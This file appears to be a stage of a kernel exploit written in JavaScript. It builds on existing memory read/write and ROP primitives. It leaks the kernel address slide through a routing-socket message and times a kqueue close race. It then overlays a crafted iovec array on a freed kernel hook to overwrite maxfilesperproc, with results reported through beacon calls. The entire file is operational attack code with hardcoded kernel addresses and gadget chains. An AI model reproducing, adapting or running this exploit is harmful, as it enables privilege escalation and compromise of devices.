// probe385 — helper arms+closes the burst, then blocks in sendmsg holding the
// 112-byte iovec chunk (zone 128) for 200 ms. No bind storm, no leak.
//
// iovec layout maps onto the freed hook:
//   +0x48 iov[4].len = 0
//   +0x50 iov[5].base low16 = 128      (ta_pending = write value)
//   +0x58 iov[5].len         = thunk    (0x80472868+slide)
//   +0x60 iov[6].base        = maxfilesperproc+slide
// iov[0].len cancels the huge thunk so uio_resid == 1 and the send blocks.
//
// R0  kqA, kqC, AF_ROUTE socket, socketpair
// R1  fill the socketpair; RTM_GET leak
// R2  calibration; baseline poll(129)
// R3  build iov; spawn helper (arm -> close -> sendmsg); main sleeps 100 ms
// R4  poll(129) then poll(128)
// R5  poll(129) again
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28, write: 4, recvfrom: 29, nanosleep: 240, poll: 209 };
const CLOCK_MONOTONIC = 4;
const K = 900, BASE_NS = 100000, CAL_NS = 200000;
const P385_SOL_SOCKET = 0xffff, P385_SO_SNDBUF = 0x1001, P385_SO_SNDTIMEO = 0x1005, P385_MSG_DONTWAIT = 0x80;
const P385_SCG = 0xffffffff83b5c310n, P385_RET180 = 0xffffffff80d08650n;
const P385_THUNK0 = 0xffffffff80472868n, P385_MAXF0 = 0xffffffff83b60428n;
const P385_BIG = 129, P385_VAL = 128;
let ch = 0, tsArr = 0, sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0;
let opt = 0, rtmts = 0, sleep100 = 0, parkTs = 0, pbig = 0, clk0 = 0, clk1 = 0;
let hst = 0, hparam = 0, htl = 0, hct = 0, hpt = 0, hslot = 0, hslot2 = 0;
let kqA = -1, kqC = -1, rtmFd = -1, sv0 = -1, sv1 = -1;
let aNs = 1000, calOk = -1, leakOk = 0, P385_SLIDE = 0n, rtmRecv = -2;
let basePoll = -2, post129 = -2, post129e = -1, post128 = -2, post128e = -1;
let late129 = -2, late129e = -1, helperRet = -2, harm = -2, hclose = -2;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0);
  write16(ch + 0, 0x1f0);
  write8(ch + 2, 5); write8(ch + 3, 4);
  write32(ch + 12, 0x41); write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58); write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff); write8(ch + 0xf1, 28);
}
function buildIov() {
  const thunk = P385_THUNK0 + P385_SLIDE;
  const target = P385_MAXF0 + P385_SLIDE;
  const cancel = ((1n << 64n) - thunk + 1n) & 0xffffffffffffffffn;
  const low = BigInt(ch) & 0xffffn;
  const off = Number((BigInt(P385_VAL) - low) & 0xffffn);
  const pend = ch + off;
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);     write64(iov + 0 * 16 + 8, cancel);
  write64(iov + 5 * 16, pend);   write64(iov + 5 * 16 + 8, thunk);
  write64(iov + 6 * 16, target); write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function buildBig() {
  for (let i = 0; i < P385_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function buildHelper(t) {
  const hH = hst + 0x400;
  const hb = [];
  const B = (x) => hb.push(x);
  B(t.pop_rax); B(t.ret);
  B(t.pop_rax); B(SYS.kevent);
  B(t.pop_rdi); B(kqC);
  B(t.pop_rsi); B(ch);
  B(t.pop_rdx); B(K);
  B(t.pop_rcx); B(0);
  B(t.pop_r8); B(0);
  B(t.pop_r9); B(0);
  B(t.syscall_wrapper);
  B(t.pop_rdi); B(hslot); B(t.store_rax);
  B(t.pop_rax); B(SYS.close);
  B(t.pop_rdi); B(kqC);
  B(t.syscall_wrapper);
  B(t.pop_rdi); B(hslot2); B(t.store_rax);
  // blocking sendmsg holds the iovec array
  B(t.pop_rax); B(SYS.sendmsg);
  B(t.pop_rdi); B(sv0);
  B(t.pop_rsi); B(msg);
  B(t.pop_rdx); B(0);
  B(t.syscall_wrapper);
  const park = hb.length;
  B(t.pop_rax); B(SYS.nanosleep);
  B(t.pop_rdi); B(parkTs);
  B(t.pop_rsi); B(0);
  B(t.syscall_wrapper);
  B(t.pop_rsp); B(hH + park * 8);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(hparam + 0x00, t.pop_rax);
  write64(hparam + 0x10, hst);
  write64(hparam + 0x18, 0x400);
  write64(hparam + 0x20, htl);
  write64(hparam + 0x30, hct);
  write64(hparam + 0x38, hpt);
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16);
  opt = malloc(16); rtmts = malloc(16); sleep100 = malloc(16); parkTs = malloc(16);
  pbig = malloc(P385_BIG * 8);
  clk0 = malloc(16); clk1 = malloc(16);
  hst = malloc(0x1800); hparam = malloc(0x68);
  htl = malloc(0x40); hct = malloc(8); hpt = malloc(8); hslot = malloc(8); hslot2 = malloc(8);
  write32(sndbuf, 1024);
  write64(timeo, 0n); write64(timeo + 8, 200000n);
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  write64(sleep100, 0n); write64(sleep100 + 8, 100000000n);
  write64(parkTs, 100n); write64(parkTs + 8, 0n);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    writeRtmMsg();
    const plan = [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P385_SOL_SOCKET, P385_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P385_SOL_SOCKET, P385_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' }];
    for (let i = 0; i < 8; i++) plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 4096, P385_MSG_DONTWAIT, 0, 0], tag: 'fill' + i });
    plan.push({ rax: SYS.setsockopt, address: t.syscall_wrapper, args: [rtmFd, 0xffff, 0x20, opt, 16], tag: 'rtmsopt' });
    plan.push({ rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'rtmwrite' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep' });
    plan.push({ rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv' });
    plan.push({ rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'rtmclose' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 2) {
    fillCalib(); buildBig();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P385_BIG, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    if (!leakOk) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
    fillBurst(); buildIov();
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    buildHelper(t);
    return [
      { address: thrNew, args: [hparam, 0x68], tag: 'helper' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep100, 0], tag: 'sleep' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 4) {
    buildBig();
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P385_BIG, 0], tag: 'post129' },
      { address: t.errno_fn, args: [], tag: 'errno' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P385_BIG - 1, 0], tag: 'post128' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P385_BIG, 0], tag: 'late129' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC = num(v[2]); rtmFd = num(v[3]);
    try { sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0); } catch (x) {}
    return false;
  }
  if (R === 1) {
    rtmRecv = num(v[14]);
    try {
      const a = BigInt.asUintN(64, read64(ch + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(ch + 0x400 + 0x180));
      const s1 = a - P385_SCG, s2 = b - P385_RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { P385_SLIDE = s1; leakOk = 1; } else leakOk = 0;
      beacon('P385L', `recv=${rtmRecv}|slide=0x${P385_SLIDE.toString(16)}|ok=${leakOk}`);
    } catch (x) { leakOk = 0; beacon('P385L', `recv=${rtmRecv}|fail`); }
    return false;
  }
  if (R === 2) {
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else calOk = 0;
    } catch (x) { calOk = -1; }
    basePoll = num(v[5]);
    beacon('P385CAL', `a=${aNs.toFixed(2)}ns|ok=${calOk}|basePoll129=${basePoll}`);
    return false;
  }
  if (R === 3) {
    helperRet = num(v[1]);
    try { harm = read_uint32(read_memory(hslot, 4, 's'), 0); hclose = read_uint32(read_memory(hslot2, 4, 's'), 0); } catch (x) {}
    beacon('P385H', `helper=${helperRet}|harm=${harm}|hclose=${hclose}|a=${aNs.toFixed(1)}|slide=0x${P385_SLIDE.toString(16)}`);
    return false;
  }
  if (R === 4) {
    post129 = num(v[1]);
    const e1p = v[2]; if (e1p !== null && e1p !== undefined) post129e = errnoAt(e1p);
    post128 = num(v[3]);
    const e2p = v[4]; if (e2p !== null && e2p !== undefined) post128e = errnoAt(e2p);
    beacon('P385P', `post129=${post129}/${post129e}|post128=${post128}/${post128e}`);
    return false;
  }
  late129 = num(v[1]);
  const ep = v[2]; if (ep !== null && ep !== undefined) late129e = errnoAt(ep);
  beacon('P385LATE', `late129=${late129}/${late129e}`);
  return false;
}
function poc_finish() {
  beacon('P385', `slide=0x${P385_SLIDE.toString(16)}|leak=${leakOk}|a=${aNs.toFixed(1)}|base=${basePoll}|helper=${helperRet}/${harm}/${hclose}|post129=${post129}/${post129e}|post128=${post128}/${post128e}|late=${late129}/${late129e}`);
}
